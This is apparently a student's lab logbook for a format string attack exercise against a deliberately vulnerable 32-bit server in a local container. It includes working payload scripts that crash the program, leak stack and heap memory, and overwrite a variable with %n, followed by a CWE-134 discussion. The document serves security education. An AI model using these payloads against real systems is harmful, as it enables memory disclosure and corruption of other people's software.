<h1>Format String Attack Lab</h1>
<h2>Environment setup</h2>

We started the lab by running `sudo sysctl -w kernel.randomize_va_space=0` to disable address randomization.

<figure>
<img src="images/logbook6/1.png"/>
<figcaption><strong>Figure 1:</strong> Disabling address randomization</figcaption>
</figure>

We proceeded to compile the program using `make && make install`.

<figure>
<img src="images/logbook6/2.png"/>
<figcaption><strong>Figure 2:</strong> Compiling the Program </figcaption>
</figure>

Then started the server in a new terminal by running `dcbuild` followed by `dcup` in the `/ftm-containers` folder. We kept that terminal open throughout the lab so we could monitor the server output.

<figure>
<img src="images/logbook6/3.png"/>
<img src="images/logbook6/4.png"/>
<figcaption><strong> Figure 3 & 4:</strong> Docker build to building the server </figcaption>
</figure>

<img src="images/logbook6/5.png"/>
<figcaption><strong>Figure 5:</strong> Docker compose up to run the container </figcaption>
</figure>

<h2>Question 1</h2>
<h3>Task 1: Crashing the Program</h3>

In this task we used the server running on 10.9.0.5, which runs a 32-bit program with a format-string vulnerability.

We first sent a message (`echo hello | nc 10.9.0.5 9090`) to the target container to check if everything was working as expected. 

<figure>
<img src="images/logbook6/6.png"/>
<figcaption><strong>Figure 6 :</strong> Echo hello and result in target container</figcaption>
</figure>

Our main job in this lab is to construct different payloads to exploit the format-string vulnerability in the server.

The attack-code directory contains a sample script build_string.py that demonstrates how to construct payloads.

To crash the program, we did
<code>python3 build_string.py</code>
and 
<code>cat badfile | nc 10.9.0.5 9090</code>
and pressed 
<code> Ctrl + C </code>.

Provided Code in Lab:

``` #!/usr/bin/python3
import sys

N = 1500
content = bytearray(0x0 for i in range(N))

number  = 0xbfffeeee
content[0:4]  =  (number).to_bytes(4,byteorder='little')

content[4:8]  =  ("abcd").encode('latin-1')

s = "%.8x"*12 + "%n"

fmt  = (s).encode('latin-1')
content[8:8+len(fmt)] = fmt

with open('badfile', 'wb') as f:
  f.write(content)
```

<figure>
<img src="images/logbook6/7.png"/>
<figcaption><strong>Figure 7:</strong> Program Crash Result in Server </figcaption>
</figure>

We observed that the (^_^)(^_^) Returned properly (^_^)(^_^) line was missing from the server output for that connection, indicating the child process crashed.
The program crashes because the <code>%n</code> attempts to write the number of characters printed so far into an memory region controlled by us. Since the memory allocation is not done properly the program crashes.


<h3> Task 2: Printing Out the Server Program’s Memory</h3>
<h4> Task 2.A: Stack Data</h4>
In this task, the goal was to print out the data on the stack. 

Initially we used <code> echo -e "%08x %08x %08x %08x" | nc 10.9.0.5 9090</code> to print out the first four stack words. On the run, we noticed those four words were program internals, but not the bytes of our input buffer. That means our input is deeper on the stack, so four %08x was not enough to reach it.

<figure>
<img src="images/logbook6/8.png"/>
<figcaption><strong>Figure 8:</strong> Wrong code: echo -e "%08x %08x %08x %08x" </figcaption>
</figure>


We then realized that we needed to write code where we had payload that started with AAAA followed by 100 %x specifiers, to get the desired result. We placed this code in the format_string variable and print it directly to the server.

``` 
format_string=$(python3 - <<'PY'
import sys
sys.stdout.buffer.write(b"AAAA" + (b"-" + b"%x") * 100 + b"\n") #separated by "-" for readability
PY
)

echo -n "$format_string" | nc 10.9.0.5 9090

```

<figure>
<img src="images/logbook6/9.png"/>
<figcaption><strong>Figure 9:</strong> Results os stack words print</figcaption>
</figure>
The use of <code>%x</code> was necessary to traverse the stack.
"AAAA" is equivalent to "41414141", in hexadecimal. As we can see by the results, this appears in the 64th position. Which indicates that 64 %x specifiers are needed to print our 4 bytes from the stack data.

<h4> Task 2.B: Heap Data</h4>

The objective of this task was to print out the secret message stored in the heap area, by finding out the address of the string from the server printout. 
As displayed in the server's output, the secret message is in address <code>0x080b4008</code>.

We ran the code a similar way as in the previous task, but proceeded to place the address of the secret message at the beginning of the payload and add a single %s to instruct the server to read a string from the stack, which will be the address of the secret message.

``` 
format_string=$(python3 - <<'PY'
import struct, sys
secret = 0x080b4008
sys.stdout.buffer.write(struct.pack("<I", secret) + b"%64$s\n")
PY
)

echo -e "$format_string" | nc 10.9.0.5 9090
```
<figure>
<img src="images/logbook6/10.png"/>
<figcaption><strong>Figure 10:</strong> Secret String Code & Result </figcaption>
</figure>

As shown, we successfully retrieved the secret string from the heap  by placing the address of the string at the start of the input and using <code>%s</code>.This makes <code>printf</code>interpret it as a pointer an print the string from that location.

<h3> Task 3: Launching Attack on 32-bit Program</h3>

Since most of the format strings constructed can be quite long, it is better to use a program to do attacks. Here we opted by construct upon the given initial <code> build_string</code> template file to:

<h4> Task 3.A: Change the value to a different one </h4>

In this task, we needed to change the content of the target variable to something else.
As displayed in the server's output, the original value was 0x11223344 and its address in memory was 0x080e5068.

``` 
#!/usr/bin/python3
import sys

address = 0x080e5068
a_bytes = (address).to_bytes(4,byteorder='little')

payload = a_bytes + b"%x"*63 + b"%n" 

with open('badfile', 'wb') as f:
  f.write(payload)
```

<figure>
<img src="images/logbook6/11.png"/>
<figcaption><strong>Figure 11 :</strong>  Change the value to a different value </figcaption>
</figure>

**Code and Results:**

In this task we used the %n format specifier, which causes printf to store the number of characters it has printed so far into a memory location specified on the stack. We placed the target variable’s address (0x080e5068) at the start of our input, advanced through 63 stack arguments (so the address occupies the argument slot consumed by the subsequent %n), and then invoked %n. When the format string executed, it wrote the printed-character count into 0x080e5068. The server log shows the target value changes from 0x11223344 to 0x000000ee, confirming the success of the overwrite.

<h4> Task 3.B: Change the value to 0x5000</h4>

Similarly to the previous task, here we need to change the content of the
target variable, but to the to a specific value of 0x5000.

``` 
#!/usr/bin/python3
import sys

N = 1500
content = bytearray(0x0 for i in range(N))

n = 0x5000 - 4 - 62 * 8

number  = 0x080e5068 #target variable address
content[0:4]  =  (number).to_bytes(4,byteorder='little')


s = "%.8x" * 62 + f"%.{n}x" + "%n"

fmt  = (s).encode('latin-1')
content[4:4+len(fmt)] = fmt

with open('badfile', 'wb') as f:
  f.write(content)
```

<figure>
<img src="images/logbook6/12.png"/>
<figcaption><strong>Figure 12 :</strong>  Change the value to a different value </figcaption>
</figure>

**Code and Results:**

In this task we extended the same technique as per the previous one to control which value is written. We again put the `target` address (`0x080e5068`) at the start of the payload. The format string then prints a predictable amount of data: 62 repetitions of `%.8x` (each prints exactly 8 characters) and a final `%.{n}x` field that prints `n` extra characters. By choosing `n` so that the total number of characters printed equals `0x5000`, the subsequent `%n` writes the value `0x00005000` into the target address. The server log confirms this: the `target` was `0x11223344` before the exploit and `0x00005000` after, demonstrating that we successfully wrote the exact value `0x00005000` into memory.


<h2>Question 2</h2>

**CWE-134 (Use of Externally-Controlled Format String)** 

According to the CWE entry (https://cwe.mitre.org/data/definitions/134.html):

>The product uses a function that accepts a format string as an argument, but the format string originates from an external source.

This vulnerability is independent of whether the format string is stored on the stack, heap, or in static memory. The root problem is that an attacker controls the format specifiers that printf (and related functions) will parse, which enables reading or writing memory via directives such as %x, %s, and %n.

However, some exploitation techniques rely on the format string being placed on the stack so that the bytes of the input appear at predictable argument positions for printf. That is the model used in Task 2.A.

If the format string is allocated on the **heap** instead of the stack, attacks that depend on treating the input bytes as successive stack arguments become impractical or much harder. In particular, the following approaches are likely to fail:

- **Task 2.A (stack probing):** probing/counting `%x` to find where the first four input bytes appear assumes those bytes occupy successive stack slots that `printf` will read. If the input is on the heap, those assumptions no longer hold.  
- **Non-positional Task 3 method:** printing a sequence of `%x` fields and then using `%n` to write to an address by simple offset counting also assumes a fixed stack layout; that breaks when the payload is not placed where `printf` expects its arguments.

In conclusion, the **CWE-134 exists whenever attacker-controlled input is used as a format string.** The allocation location affects which exploitation techniques are practical, but not whether the vulnerability exists.
